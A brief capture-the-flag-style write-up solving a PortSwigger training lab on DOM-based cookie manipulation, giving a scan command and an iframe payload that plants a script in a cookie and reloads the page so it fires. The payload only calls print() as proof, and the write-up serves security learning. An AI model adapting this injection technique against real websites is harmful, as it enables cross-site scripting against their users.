# DOM-based cookie manipulation

https://portswigger.net/web-security/dom-based/cookie-manipulation/lab-dom-cookie-manipulation

## Exploit

1. `python -m lib.dom.scan <lab-url>/product?productId=1` — identify the source and sink.
2. Store this on the exploit server and Deliver to victim:
   ```
   <iframe src="<lab-url>/product?productId=1&'><script>print()</script>"
           onload="if(!window.x){this.src='<lab-url>/';window.x=1}"></iframe>
   ```
3. The first load writes the payload into the cookie, the reload reflects it into the sink → `print()` fires; the lab is solved.
